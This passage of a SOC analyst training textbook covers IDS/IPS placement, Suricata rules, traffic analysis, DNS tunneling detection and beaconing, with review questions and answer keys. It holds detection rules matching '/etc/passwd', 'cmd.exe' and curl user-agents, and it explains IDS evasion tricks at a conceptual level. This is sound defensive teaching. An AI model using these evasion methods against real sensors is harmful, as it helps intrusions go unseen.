Signature engines and anomaly detectors stand between network traffic and the SOC dashboard. Yet placing a **NIDS/NIPS** in the wrong choke point, deploying an inline IPS in **fail-closed** mode without staging, or misunderstanding **evasion tricks** (overlapping IP fragments, TCP stream segmentation, encrypted TLS payloads) either floods analysts with false positives or misses active intrusions completely.

After this chapter you will be able to:

- Compare **NIDS** (passive detection), **NIPS** (inline prevention), and **HIDS** (host-based telemetry).
- Evaluate detection engines: **Signature-based**, **Protocol Anomaly**, **Behavioral/Statistical**, and **Reputation/TI**.
- Design **IDS/IPS sensor placement** (`Internet Edge`, `DMZ`, `Data Center East-West`) and recognize oversubscription & asymmetric-routing drops.
- Read Snort/Suricata rule structure (`action proto src sport -> dst dport (msg; content; flow; sid; rev;)`).
- Explain **IDS evasion techniques** (`IP fragmentation`, `overlapping TCP segments`, `URL encoding`, `TLS encryption`) and safe **IPS rollout** (`detect-only -> alert -> selective drop`, `fail-open` vs `fail-closed`).

Prerequisites: Chapters 37 (IDS/IPS Basics) and 60 (SPAN vs TAP & Wireshark).

---

## 69.1 NIDS vs NIPS, Detection Methods & Sensor Placement (P4-092 to P4-094)

| Dimension | NIDS (Passive Sensor) | NIPS (Inline Bridge) |
| :--- | :--- | :--- |
| **Wiring** | Attached to **TAP / SPAN mirror** (out-of-band) | Inline **between** two network segments (`eth0 <-> eth1`) |
| **Packet Action** | Generates **Alert** only (can send reactive TCP `RST`, often loses race) | Actively **`DROP`s / `REJECT`s** malicious flows before reaching target |
| **Availability Risk** | Zero risk of breaking production network if sensor crashes | **Single point of failure** if misconfigured (`fail-closed` outage!) |

### Core Detection Methodologies
1. **Signature-Based:** Fast exact pattern/byte/regex matching (`content:"/etc/passwd";`). Catches known CVEs & exploits reliably; **zero false positives if well-written, misses zero-days and obfuscated payloads**.
2. **Protocol Anomaly / Stateful Inspection:** Flags violations of RFCs (e.g., DNS reply on port 53 containing non-DNS binary shellcode, or HTTP method `FOOBAR`).
3. **Behavioral / Statistical:** Baselines normal bytes/sec, unique destinations, or connection timing to catch unknown C2 beaconing or data exfiltration.

### Sensor Placement Strategy
- **Outside Perimeter Firewall:** Noisy (logs thousands of internet scanners already dropped by firewall!).
- **Inside Perimeter / DMZ Segment:** **Best North-South spot** — sees only traffic that actually *passed* firewall ACLs plus DMZ server replies!
- **Internal Core / Data Center East-West:** Catches lateral movement (SMB/WinRM/Kerberos) that never crosses the perimeter!

> **SAMJHO (Hinglish)**
> NIDS ko firewall ke **bahar** mat lagao warna internet ke random bots se lakhon bekaar alerts aayenge! Best placement hai **firewall ke andar (DMZ & Internal Core)** — taaki tumhe sirf wo attacks dikhen jo firewall paar karke andar aaye hain, PLUS internal East-West lateral movement!

---

## 69.2 Snort/Suricata Rule Anatomy & Protocol Inspection (P4-095, P4-096)

Every signature rule has a **Rule Header** and **Rule Options**:

```text
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"SOC Suspicious User-Agent curl"; flow:established,to_server; http.user_agent; content:"curl/"; nocase; sid:9000101; rev:1;)
```

- **Header:** `Action` (`alert`/`drop`/`pass`) + `Proto` (`tcp`/`udp`/`http`/`dns`/`tls`) + `Src IP/Port` + `Direction` (`->` or `<>`) + `Dst IP/Port`.
- **Stream Reassembly:** Inspecting individual packets fails if an attacker splits `"union select"` across two packets! IDS engines reassemble TCP streams in memory so signatures scan continuous application payloads (`flow:established,to_server`).
- **Encrypted Payload Limitation:** Once HTTPS encrypts the payload (`TLS 1.3`), a passive NIDS **cannot** match `http.uri` or `content:"cmd.exe"` unless fed decrypted traffic from a TLS-inspection proxy/broker—it can only inspect unencrypted **TLS ClientHello metadata (`SNI`, `JA3/JA4`, cert)**!

---

## 69.3 IDS Evasion, Blind Spots & Safe IPS Rollout (P4-097 to P4-101)

### Classic Attackers' Evasion Tricks
1. **Fragmentation & Overlapping TCP Segments:** Attackers send overlapping IP fragments or TCP segments (`Packet 1: "GET /ind"`, `Packet 2: "/admin"` overlapping bytes). If the IDS resolves overlaps differently from the target OS (Linux vs Windows **Stream Normalization** difference!), the IDS sees harmless `/index` while the server executes `/admin`!
2. **Encoding Variations:** Double URL-encoding (`%252e`), UTF-16, or HTTP chunked-encoding tricks evading naive raw byte signatures (mitigated by IDS app-layer normalizers).
3. **Sensor Overload / Capture Loss (`Oversubscription`):** Blasting dummy traffic forces an undersized NIDS sensor to drop packets (`capture_loss > 0%`), letting the real exploit slip past uninspected!

### Safe IPS Prevention Rollout (Never Break Production!)
1. **Detect-Only / Alert Mode First (1–2 weeks):** Monitor rule hit counts, triage **False Positives** (`FP`), add `suppress` / `threshold` exceptions or asset context.
2. **High-Confidence Drop Staging:** Flip *only* proven zero-FP critical rules (known ransomware C2s, high-confidence CVEs) to `drop`.
3. **Fail-Open vs Fail-Closed:** Business availability networks normally configure hardware bypass NICs **`fail-open`** (if IPS crashes, traffic keeps flowing); ultra-sensitive high-security enclaves use **`fail-closed`** (preferring outage over uninspected traffic).

---

## Lab 69.1: Check Sensor Drops, Rule Replay & False-Positive Triage

```bash
# 1. Verify Suricata/Zeek interface packet drop rate (oversubscription check!)
grep -iE "capture.kernel_drops|drop" /var/log/suricata/stats.log | tail -n 10

# 2. Replay an attack PCAP offline against local Suricata rules to validate detection BEFORE production deploy
suricata -r attack_sample.pcap -c /etc/suricata/suricata.yaml -S ./test_local.rules -l ./test_out/
cat ./test_out/fast.log
```

---

## Common Mistakes

1. Switching an inline IPS directly into `drop` mode across 30,000 community rules on Day 1 — causing widespread business outages from false positives!
2. Placing a NIDS outside the internet firewall and burying SOC analysts under millions of blocked internet port-scan alerts.
3. Ignoring `capture.kernel_drops` on sensors — thinking "zero alerts" means "safe", when the sensor is silently dropping 40% of packets!

---

## Chapter 69 Summary

- **NIDS** inspects passive TAP/SPAN feeds without outage risk; **NIPS** sits inline to block (`fail-open` vs `fail-closed`), always deployed in staged alert->tuning->drop phases.
- **Stream reassembly** and **protocol normalizers** counter fragmentation and encoding evasions, while **encrypted TLS payloads** restrict passive NIDS to handshake metadata (`SNI`, `JA3/JA4`, certs).
- Continuously audit sensor health (`kernel_drops`), asymmetric routing visibility, and forward alerts as structured **EVE JSON** to the SIEM.

> **SAMJHO (Hinglish)**
> IDS/IPS mein 3 interview traps: (1) **NIPS** ko kabhi bina 1–2 week alert-tuning ke `drop` mode par mat dalna warna legitimate traffic block ho jayega; (2) **Fragmentation overlap / TCP segmentation** se attacker IDS aur server ke OS ko alag-alag data dikha kar evade kar sakta hai (stream normalization chahiye); aur (3) Agar sensor par **`kernel_drops`** badh rahe hain to attack miss ho sakta hai!

---

## Chapter 69 Questions

### Section A: Multiple Choice
1. An attacker splits an SQL injection string across three tiny TCP segments and sends overlapping byte offsets to confuse passive inspection. Which IDS capability is required to catch this?
   A. Ping Sweep
   B. **Stateful TCP stream reassembly with OS-aware overlap normalization**
   C. Changing NIDS to `fail-open`
   D. Disabling `HOME_NET`
2. Where is the best primary placement for a North-South perimeter NIDS sensor to avoid noisy blocked internet scanner alerts while seeing successful threats?
   A. Directly on the ISP modem *outside* the perimeter firewall
   B. **Behind the perimeter firewall (DMZ / internal edge)** via TAP/NPB
   C. Only on the printer VLAN
   D. Inside a disabled switchport
3. Which IPS failure mode keeps network traffic flowing if the inline IPS hardware loses power or crashes?
   A. `fail-closed`
   B. **`fail-open`** (bypass NIC relay)
   C. `drop-all`
   D. `reject-all`

### Section B: Short Answer
1. What happens to signature matching like `content:"/admin.php";` inside a passive NIDS when traffic switches to HTTPS (`TLS 1.3`) without TLS decryption?
2. Why should new IPS signatures always run in `alert` mode before switching to `drop`?

### Section C: Scenario
1. Your sensor health dashboard reports `capture.kernel_drops = 38%` during peak daytime hours, and a simulated exploit test PCAP passed undetected. Diagnose the issue and propose two fixes.

### Section D: Practical
1. Write a Suricata CLI command to replay `exploit.pcap` offline against `/etc/suricata/custom.rules` and write output logs to `/tmp/suricata_test`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Payload bytes are encrypted; NIDS cannot inspect HTTP URIs or bodies and can only examine unencrypted TLS handshake metadata (`SNI`, `JA3/JA4`, certificate fields). (2) To measure real hit rates, suppress false positives against legitimate business apps, and prevent production outages.
- **Section C:** The sensor CPU/NIC ring buffer is oversubscribed and dropping 38% of packets before the IDS engine inspects them. Fixes: enable `AF_PACKET`/PF_RING multi-worker pinning + NIC RSS, apply BPF filters to skip trusted high-volume video/backup noise, or upgrade/shard sensor capacity.
- **Section D:** `suricata -r exploit.pcap -S /etc/suricata/custom.rules -l /tmp/suricata_test`

---

# Chapter 70: Network Traffic Analysis (NTA) and NetFlow Triage for SOC

Module 85  |  Index topics P4-102 to P4-111

### Chapter Overview

Whether hunting through a gigabyte PCAP in Wireshark or pivoting across 10 million NetFlow rows in a SIEM, **Network Traffic Analysis (NTA)** turns raw packets and flow summaries into clear attacker stories. A skilled L2 SOC analyst doesn't read packets line by line—they start top-down with **5-tuple conversations**, **protocol hierarchy**, **directionality (`bytes in/out`)**, and **anomaly baselines** (`rare destinations`, `source fan-out`, `beaconing`, `exfil bursts`), then zoom into suspicious streams.

After this chapter you will be able to:

- Navigate **Packet -> Frame -> Flow -> Session -> Conversation** hierarchies systematically during triage.
- Select optimal capture sources (`Host`, `TAP`, `SPAN`, `Cloud Traffic Mirror`) and snaplen/ring-buffer settings.
- Execute a fast **Wireshark Top-Down Analysis Workflow** (`Protocol Hierarchy`, `Conversations`, `Endpoints`, `Expert Information`, `Follow Stream`).
- Interpret TCP flow diagnostics (`SYN`, `RST`, `Retransmission`, `Zero Window`, `Handshake Duration`) and UDP/ICMP errors.
- Hunt anomalies in **Flow Telemetry (`NetFlow/IPFIX/sFlow`)**: outbound byte spikes, rare ASN/ports, **source fan-out** vs **destination fan-in**, and encrypted TLS/QUIC metadata.

Prerequisites: Chapters 60 (Wireshark/tcpdump) and 61 (NetFlow/IPFIX/sFlow).

---

## 70.1 Packet vs Flow Telemetry & Wireshark Top-Down Workflow (P4-102 to P4-104)

| Level | Data Available | Best SOC Tool | When to Use |
| :--- | :--- | :--- | :--- |
| **Flow (`NetFlow/IPFIX`)** | 5-tuple, `start/end`, `duration`, `bytes_in/out`, `packets_in/out`, TCP flags summary | SIEM / Flow Collector | Long-term hunting (30–90 days): spotting **beaconing**, scans, and multi-GB **exfiltration** |
| **Metadata (`Zeek`)** | Flow + parsed DNS queries, HTTP hosts/URIs, TLS SNI/JA3, file hashes | Zeek -> SIEM (`Splunk`/`Elastic`) | Daily Tier-1/Tier-2 SOC investigation & correlation |
| **Full Packet (`PCAP/PCAPNG`)** | 100% raw bytes on wire | Wireshark / `tshark` / `NetworkMiner` | Deep Tier-2/IR: **file carving**, exact exploit payload proof, TCP stream reconstruction |

### Wireshark 5-Minute Top-Down Triage (Never Scroll Packet #1->#100,000!)
1. **Statistics -> Protocol Hierarchy:** Immediately spot unexpected protocols (e.g., `SMB`, `Telnet`, `IRC`, `GRE`, or `30% DNS`!).
2. **Statistics -> Conversations (TCP/UDP Tabs):** Sort by **`Bytes`** (find massive exfil/malware downloads) and **`Packets`** (find scans/C2 bursts).
3. **Statistics -> Endpoints:** Check external public IPs, ports, and `Bytes Tx` vs `Bytes Rx`.
4. **Analyze -> Expert Information:** Instantly surfaces TCP resets, zero-windows, malformed packets, and duplicate IPs.
5. **Right-click -> Follow -> TCP/HTTP/TLS Stream:** Read full reconstructed session in seconds!

> **SAMJHO (Hinglish)**
> Badi PCAP file kholte hi packet #1 se neeche scroll kabhi mat karna! Top-down rule follow karo: pehle **Protocol Hierarchy** (weird protocol dekho) -> phir **Conversations** ko `Bytes` aur `Packets` par sort karo -> phir suspicious stream par **Follow TCP/HTTP Stream** karo! 5 minute mein asli incident mil jayega.

---

## 70.2 TCP/UDP/ICMP & Application Metadata Clues (P4-105 to P4-107)

- **TCP Flow Signals:**
  - High `SYN` with zero `SYN-ACK` -> port scan or firewall blocking C2.
  - Sudden **`RST`** from internal server right after receiving payload -> rejected exploit or host firewall reset.
  - **`TCP Zero Window`** -> receiver buffer full (slow app, scanning DoS, or overwhelmed server).
  - Long **handshake duration** (`SYN` -> `SYN-ACK` > 300ms) -> distant overseas proxy/VPN C2 hop!
- **UDP & ICMP Signals:**
  - Spike in **`ICMP Type 3 Code 3` (Port Unreachable)** -> host being UDP-scanned!
  - Huge **`ICMP Echo` payloads** (`> 100` bytes with varying ASCII/Base64 content) -> **ICMP Tunneling** (`ptunnel` / `icmpsh`)!
- **Application Metadata:** Look for `DNS` NXDOMAIN floods, `HTTP` POSTs to raw IPs (`Host: 198.51.100.22`), `TLS ClientHello` self-signed certs or strange `SNI`, `SMB` `Tree Connect` to `ADMIN$`, and `SSH` version banners running on non-22 ports (`TCP 443`).

---

## 70.3 Flow Baselines, Fan-Out / Fan-In & SOC Hunting Metrics (P4-108 to P4-111)

| Anomaly Pattern | Meaning in Flow Telemetry | Likely Threat |
| :--- | :--- | :--- |
| **Source Fan-Out Spike** | 1 internal IP -> 100+ unique dst IPs or ports | Worm propagation, horizontal lateral scan, Nmap |
| **Destination Fan-In Spike** | 50 internal hosts -> 1 rare external IP on port `8443` | Multi-host C2 infection / watering-hole malware |
| **Outbound Byte Asymmetry** | `orig_bytes >> resp_bytes` (e.g., 500 MB out, 2 MB in) from workstation/DB | **Data Exfiltration**! (Normal web browsing is `resp_bytes >> orig_bytes`!) |
| **Long Flow Duration + Small Bytes** | 8-hour connection transferring only 12 KB | Interactive **reverse shell** / SSH/WebSocket C2 keepalive |
| **Non-Standard Port Protocol** | SSH banner or TLS handshake on port `53`, `80`, or `8088` | Firewall egress bypass |

```bash
# 1. tshark: Top TCP conversations sorted by total bytes transferred (catch exfiltration/drops!)
tshark -r case.pcap -q -z conv,tcp | head -n 25

# 2. Detect abnormally large ICMP packets (possible ICMP tunneling > 100 bytes!)
tshark -r case.pcap -Y "icmp && frame.len > 120" -T fields -e frame.time -e ip.src -e ip.dst -e frame.len -e data.text

# 3. Spot asymmetric uploaders in Zeek conn.log (orig_bytes > 10x resp_bytes and > 1MB)
awk -F'\t' '$1 !~ /^#/ && $10 > 1000000 && $10 > ($11 * 10) {print $3, $5, $6, "OUT="$10, "IN="$11}' conn.log
```

---

## Lab 70.1: Execute 5-Minute NTA Triage on a Suspect PCAP

```bash
# Step 1: Protocol distribution overview
tshark -r suspect_nta.pcap -q -z io,phs

# Step 2: Top talkers (IP endpoints by bytes transmitted/received)
tshark -r suspect_nta.pcap -q -z endpoints,ip | head -n 20

# Step 3: Check for SSH/TLS running on non-standard ports or direct IP HTTP Host headers
tshark -r suspect_nta.pcap -Y "(tls && tcp.port != 443) || (ssh && tcp.port != 22) || (http.host matches \"^[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+$\")" \
  -T fields -e ip.src -e ip.dst -e tcp.dstport -e http.host | sort -u
```

---

## Common Mistakes

1. Treating **outbound = download** blindly in flow logs — normal web browsing downloads far more bytes (`resp_bytes`) than it uploads (`orig_bytes`); an internal host uploading 10x more than it downloads is a major exfiltration red flag!
2. Missing **ICMP tunneling** because analysts assume `ICMP` is harmless ping traffic without checking `frame.len > 120` or payload entropy.
3. Filtering only by port number (`port 443`) instead of protocol dissector (`tls` / `ssh` / `http`) — missing C2 running SSH on port 443 or HTTP on port 8443!

---

## Chapter 70 Summary

- NTA scales across **NetFlow/IPFIX** (long-term baselines), **Zeek metadata** (fast L7 logs), and **PCAP** (full payload reconstruction).
- Wireshark top-down triage (`Protocol Hierarchy -> Conversations -> Endpoints -> Expert Info -> Follow Stream`) cuts analysis time dramatically.
- Hunt **outbound byte asymmetry**, **source fan-out**, **destination fan-in**, **long tiny-byte shells**, **ICMP payload size > 120**, and **protocol-port mismatches**.

> **SAMJHO (Hinglish)**
> NTA hunting ke 4 sureshot signals dimaag mein baitha lo:
> 1. **Normal browsing mein Download (`resp_bytes`) zyada hota hai; agar Upload (`orig_bytes`) 10x zyada hai to Data Exfiltration check karo!**
> 2. **1 IP -> 50 IPs = Fan-out (Scan/Worm)**; **20 internal IPs -> 1 unknown external IP = Fan-in (Multi-host C2)!**
> 3. **Lamba flow (ghanton) + bahut kam bytes = Interactive Reverse Shell!**
> 4. **ICMP frame size > 120 bytes = ICMP Tunneling shaq!**

---

## Chapter 70 Questions

### Section A: Multiple Choice
1. In NetFlow or Zeek `conn.log`, a workstation `10.10.4.22` normally downloads `90%` of its web bytes (`resp_bytes`). Today it sends `1.4 GB` outbound (`orig_bytes`) and receives `18 MB` (`resp_bytes`) to an unfamiliar VPS on port `443`. What does this asymmetry suggest?
   A. Normal OS patch download
   B. **Potential Data Exfiltration**
   C. DNS cache poisoning
   D. ICMP rate-limiting
2. What is the **first** recommended step in Wireshark when opening an unfamiliar 800 MB incident PCAP?
   A. Read Frame #1 through Frame #500 manually
   B. Open **Statistics -> Protocol Hierarchy** and **Conversations** to spot dominant protocols and top talkers
   C. Flush DNS cache
   D. Export all certificates randomly
3. You observe `ICMP Echo Request/Reply` packets between an internal Linux host and an external IP carrying `900-byte` payloads filled with varying Base64 strings. What is this?
   A. Normal Path MTU discovery
   B. **ICMP Tunneling** (covert C2/exfil over ICMP payloads)
   C. ARP spoofing
   D. BGP keepalive

### Section B: Short Answer
1. Explain the difference between **Source Fan-Out** and **Destination Fan-In** in network flow hunting.
2. Why does a **long-duration TCP session (e.g., 6 hours)** transferring only `18 KB` total merit SOC investigation?

### Section C: Scenario
1. While triaging `proxy_edge.pcap`, `tshark` shows SSH protocol banners (`SSH-2.0-OpenSSH`) negotiating over **TCP destination port `443`** from a build server to an unknown IP. How did this slip past a port-based firewall, and how does NTA catch it?

### Section D: Practical
1. Write a `tshark` filter to catch oversized ICMP packets (`frame.len > 120`) and list `ip.src`, `ip.dst`, and `frame.len`.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Fan-out is one source contacting many destinations (scanning/worms); fan-in is many internal sources contacting one external destination (multi-host C2 infection or watering hole). (2) Interactive reverse shells and persistent C2 keepalives hold sockets open for hours while sending small periodic keystrokes/heartbeats.
- **Section C:** A basic L4 firewall allowing outbound `TCP 443` assumes traffic on 443 is HTTPS. Application-aware NTA/Zeek (`conn.log` `service=ssh` on `id.resp_p=443`) inspects the initial SSH plaintext banner (`SSH-2.0-...`) regardless of port number (**protocol-port mismatch**).
- **Section D:** `tshark -r case.pcap -Y "icmp && frame.len > 120" -T fields -e ip.src -e ip.dst -e frame.len`

---

# Chapter 71: DNS Tunneling and Command-and-Control (C2) Detection

Module 86  |  Index topics P4-112 to P4-121

### Chapter Overview

Even the strictest air-gapped or proxy-walled corporate segments usually let internal recursive DNS resolvers forward queries outward so business apps can function. Attackers exploit this exact trust boundary (`iodine`, `dnscat2`, Cobalt Strike DNS Beacon) by encoding stolen files and shell commands inside DNS subdomain names (`QNAME`) and receiving C2 responses inside `TXT`, `CNAME`, `NULL`, or `AAAA` records. Mastering DNS tunneling telemetry, **Shannon entropy**, false-positive filtering, and **Response Policy Zones (RPZ)** is mandatory for Tier-2 SOC interviews.

After this chapter you will be able to:

- Explain how **DNS Tunneling** encodes payloads (`Base32`, `Base64-like`, `Hex`) into `QNAME` labels (max 63 chars/label, 253 total) and pulls commands via `TXT`/`NULL`/`CNAME`/`A` replies.
- Identify **DGA (Domain Generation Algorithms)** vs **DNS Tunneling** vs **Direct Resolver Bypass** (`8.8.8.8` DoH/UDP 53).
- Calculate and apply core detection indicators: **QNAME length**, **Shannon label entropy**, **unique subdomain count per base domain**, **`NXDOMAIN` ratio**, and **unusual record-type spikes (`TXT`/`NULL`)**.
- Separate true DNS tunneling from **noisy legitimate False Positives** (CDN dynamic names, **DKIM/SPF TXT lookups**, antivirus reputation queries like `*.av.vendor.com`, telemetry).
- Write Zeek (`dns.log`) & SIEM SPL detection queries and execute **RPZ sinkholing** + egress DNS lockdown.

Prerequisites: Chapters 22 (DNS), 66 (DNS Attacks), and 70 (NTA).

---

## 71.1 How DNS Tunneling & DNS C2 Work (P4-112 to P4-115)

When an infected endpoint queries `4b9f01a8c3d2...a71c.c2.evil.com`:
1. The internal stub resolver checks cache (miss—because every subdomain is unique!), forwards to the corporate recursive DNS resolver, which resolves it all the way to **`evil.com`'s authoritative server** (controlled by the attacker!).
2. Notice the stealth: **the infected workstation never opens a single direct TCP/UDP connection to the attacker's IP!** The corporate domain controller / DNS server unknowingly carries the attacker's messages out!
3. **Upload (`Exfil` / Command Output):** Data is encoded (`hex`, `base32`, `base64-url`) into long, random-looking subdomain labels (`<= 63` chars per label) with sequence numbers.
4. **Download (`C2 Tasking`):** The attacker's authoritative server replies inside **`TXT`** records (up to hundreds of bytes per response), `CNAME`, `MX`, or historical `NULL` records, using **`TTL = 0` or `1`** to defeat caching.

### DNS Tunneling vs DGA (Interview Distinction)

| Feature | **DNS Tunneling** (`dnscat2`, `iodine`) | **DGA (Domain Generation Algorithm)** |
| :--- | :--- | :--- |
| **Root Domain** | **ONE rare parent domain**, thousands of **unique subdomains** (`a91f.evil.com`, `b82d.evil.com`) | **Hundreds of completely different base domains** (`xq9z12.ru`, `m4k8p1.biz`, `w9v2a.top`) |
| **Record Types** | Heavy **`TXT`**, `NULL`, `CNAME`, or `A` with very long `QNAME`s | Standard **`A` / `AAAA`** queries |
| **Response Code** | Mostly `NOERROR` (2-way tunnel talking to active C2 NS) | Massive **`NXDOMAIN`** ratio (`90%+` failures until active C2 seed matches!) |

> **SAMJHO (Hinglish)**
> Interview mein **DNS Tunneling** aur **DGA** ka farq seedha bata dena:
> - **DNS Tunneling:** **EK hi parent domain** (`evil.com`) ke neeche **hazaaron lambe random subdomains** + zyada `TXT`/`NULL` queries + `NOERROR` replies!
> - **DGA:** **Alag-alag 500 random root domains** (`xyz123.com`, `abc987.net`) + **bahut high `NXDOMAIN` errors** kyunki malware sahi C2 seed dhoondh raha hota hai!

---

## 71.2 Tunnel Indicators vs Legitimate False Positives (P4-114, P4-116)

### Five Key Indicators to Alert On
1. **QNAME Length & Deep Labels:** Normal human browsing averages `15–35` chars (`api.github.com`); DNS tunnels regularly hit **`50–200+` characters**.
2. **High Label Shannon Entropy:** Encoded hex/base32 strings (`9a4f2c8e110b...`) score high entropy (`> 3.5` bits/char) compared to English words (`payroll.corp.local`).
3. **Unique Subdomain Count per Registered Domain:** `dc(subdomain) > 100` under one rare second-level domain from a single host in 10 minutes.
4. **Unusual Query-Type Mix:** Normal clients send `~95%+` `A` / `AAAA` / `HTTPS` queries; a workstation firing `40% TXT` or `NULL` queries is abnormal.
5. **Direct External DNS (`Resolver Bypass`):** Endpoint sending UDP/TCP `53` straight to `8.8.8.8` or `45.x.x.x` instead of corporate internal resolvers—evading resolver logging!

### Watch Out for These Legitimate False Positives! (P4-116)
Before isolating a host, rule out:
- **Anti-Virus / EDR Reputation Lookups:** Sophos, Spamhaus, Cisco Umbrella (`*.sophosxl.net`, `*.zen.spamhaus.org`) encode file hashes/IPs into long random subdomains!
- **Email Security (`DKIM` / `SPF` / `DMARC`):** Mail servers legitimately query long `TXT` records (`selector1._domainkey.vendor.com`).
- **Cloud / Kubernetes / Telemetry / CDN Discovery:** Dynamic multi-segment names (`ec2-54-12-88-9.compute-1.amazonaws.com`, `_srv._tcp` discovery, NTP pools).

---

## 71.3 Hunting in Zeek `dns.log`, SIEM & Incident Mitigation (P4-117 to P4-121)

```bash
# 1. Zeek dns.log hunt: find base domains with the most UNIQUE long subdomains (>50 chars)
awk -F'\t' '$1 !~ /^#/ && length($10) > 50 {print $3, $10}' dns.log | sort -u | head -n 25

# 2. Check unusual TXT / NULL record spikes in dns.log (field $12 = qtype_name)
awk -F'\t' '$1 !~ /^#/ && ($12=="TXT" || $12=="NULL" || $12=="PRIVATE") {print $3, $12, $10}' dns.log | head -n 20

# 3. tshark: catch direct external DNS resolver bypass (internal host querying non-approved DNS IPs!)
tshark -r perimeter.pcap -Y "dns && ip.dst != 10.0.0.10 && ip.dst != 10.0.0.11" -T fields -e ip.src -e ip.dst -e dns.qry.name | head -n 20
```

### Splunk SPL Pattern for DNS Tunneling Hunt
```spl
index=dns sourcetype=zeek:dns OR sourcetype=stream:dns
| eval qlen=len(query)
| rex field=query "(?<parent_domain>[^.]+\.[^.]+)$"
| stats count dc(query) as unique_subdomains avg(qlen) as avg_len values(qtype_name) as qtypes by src_ip, parent_domain
| where unique_subdomains > 80 AND avg_len > 45
| sort - unique_subdomains
```

### Containment & Mitigation Workflow (P4-121)
1. **Sinkhole via RPZ (Response Policy Zone):** Override the malicious domain on corporate resolvers to point to an internal sinkhole IP (`127.0.0.1` or SOC sinkhole collector) while keeping logs flowing to spot all other infected hosts!
2. **Isolate Infected Endpoint & Trace Process:** Correlate endpoint Sysmon Event ID `22` (**DNS Query** — links `query` directly to `Image` PID/executable!).
3. **Egress DNS Lockdown:** Block direct outbound `UDP/TCP 53` and unauthorized DoH (`853`/public DoH IP lists) at the firewall from everything *except* authorized internal recursive resolvers.

---

## Lab 71.1: Identify DNS Tunneling vs DGA vs False Positive

```bash
# Using tshark against a sample DNS capture:
# 1. Top 10 longest DNS queries
tshark -r dns_c2.pcap -Y "dns.flags.response == 0" -T fields -e ip.src -e dns.qry.type -e dns.qry.name \
  | awk '{print length($3), $1, $2, $3}' | sort -nr | head -n 15

# 2. Count NXDOMAIN (rcode == 3) per source IP (DGA / brute-force detector)
tshark -r dns_c2.pcap -Y "dns.flags.rcode == 3" -T fields -e ip.dst -e dns.qry.name | head -n 20
```

---

## Common Mistakes

1. Allowing workstations to send `UDP/TCP 53` directly to external resolvers (`8.8.8.8` / `1.1.1.1`)—making internal DNS logs blind to C2 and tunneling!
2. Alerting on `len(query) > 50` alone without excluding legitimate AV hash-lookup domains (`sophosxl.net`), DKIM `_domainkey` `TXT` queries, and CDN targets.
3. Blocking the C2 domain solely at the perimeter IP firewall without sinkholing on internal DNS—remember DNS tunneling bounces through your *own* internal AD/DNS server!

---

## Chapter 71 Summary

- **DNS Tunneling** abuses recursive resolution via one rare parent domain, high unique-subdomain entropy/length, and `TXT`/`NULL`/`CNAME` replies; **DGA** floods hundreds of unrelated base domains with massive `NXDOMAIN` ratios.
- Correlate Zeek `dns.log`, firewall direct-53 bypass attempts, and **Sysmon Event ID 22** to tie DNS beacons straight to malware binaries.
- Mitigate via **RPZ Sinkholing**, endpoint isolation, and **strict egress DNS policies** allowing outbound port 53 only from approved recursive resolvers.

> **SAMJHO (Hinglish)**
> DNS Tunneling rokne ka sabse bada rule: **Workstation se direct internet par port 53 (`UDP/TCP`) block hona chahiye — sirf company ke internal DNS servers bahar jaane chahiye!** Aur catch karne ke liye 4 metrics combine karo: **Long QNAME + High Entropy + High `dc(subdomain)` per domain + High `TXT`/`NXDOMAIN` ratio** (lekin AV reputation & `_domainkey` TXT false positives hata kar!).

---

## Chapter 71 Questions

### Section A: Multiple Choice
1. In DNS telemetry, host `10.5.2.18` generates 2,400 queries in 5 minutes for unique 70-character hex subdomains (`4f91a...e02.updates-cdn.xyz`) using `TXT` records with `NOERROR` responses. What is the strongest diagnosis?
   A. DGA malware failing to find C2
   B. **DNS Tunneling / C2 channel**
   C. Normal DKIM email verification
   D. ARP spoofing
2. Which Windows Sysmon Event ID links a DNS query directly to the originating local process executable?
   A. Event ID 1
   B. Event ID 3
   C. **Event ID 22 (DNSEvent)**
   D. Event ID 11
3. Why must enterprise egress firewalls block outbound `UDP/TCP 53` from all user workstations *except* corporate recursive DNS servers?
   A. To stop DHCP leases
   B. To prevent malware from bypassing internal DNS logging and RPZ sinkholing via external resolvers like `8.8.8.8`
   C. To enable QUIC
   D. To speed up local ARP

### Section B: Short Answer
1. Name two legitimate enterprise traffic sources that routinely cause false positives on "high-entropy long subdomain" or "`TXT` query" DNS rules.
2. How does a **DNS RPZ Sinkhole** aid SOC incident response better than simply dropping queries silently?

### Section C: Scenario
1. Your SIEM fires a DGA alert because workstation `WS-104` generated 450 `NXDOMAIN` responses in 3 minutes across unrelated domains (`qx882a.com`, `m2p9z.net`, `k7r1v.org`). No TCP connections followed yet. What stage of malware execution is this, and what immediate action should SOC take?

### Section D: Practical
1. Write a `tshark` filter to detect any internal host (`10.0.0.0/8`) attempting direct external DNS resolution bypassing approved internal resolvers `10.0.0.10` and `10.0.0.11`.

### Answer Key
- **Section A:** 1-B, 2-C, 3-B
- **Section B:** (1) Endpoint AV/EDR DNS hash reputation lookups (e.g., Sophos/Spamhaus) and mail-server DKIM/SPF/DMARC `_domainkey` `TXT` verifications. (2) RPZ redirects infected hosts cleanly to a benign internal collector IP, breaking C2 immediately while revealing every other infected internal host still attempting to call that domain.
- **Section C:** The malware's **DGA fallback loop** is cycling through daily seeded domains searching for an active C2 server (`T1568.002`), none of which are currently registered (`NXDOMAIN`). Immediately isolate `WS-104` via EDR before the attacker registers the next seed domain, and inspect Sysmon Event ID 22 + Event ID 1 to locate the malware binary.
- **Section D:** `tshark -r net.pcap -Y "dns.flags.response == 0 && ip.src == 10.0.0.0/8 && ip.dst != 10.0.0.10 && ip.dst != 10.0.0.11"`

---

# Chapter 72: Identifying Beaconing, Jitter and Data Exfiltration Flows

Module 87  |  Index topics P4-122 to P4-131

### Chapter Overview

After compromising an endpoint, malware rarely sits idle or maintains noisy constant shells—modern C2 frameworks (**Cobalt Strike**, **Sliver**, **Mythic**) "sleep" for `60s` or `300s`, wake up to check in (**Beaconing**), and disguise regularity with **Jitter** (randomized sleep variance like `±20%`). Meanwhile, data theft appears in flows as **asymmetric outbound byte spikes**, off-hours transfers, or archive-then-upload sequences. Detecting beaconing math and exfiltration flows separates reactive alert-clickers from proactive L2/L3 defenders.

After this chapter you will be able to:

- Explain C2 **Beaconing**, **Sleep Interval**, **Jitter**, and **Low-and-Slow Callbacks** vs persistent one-shot shells.
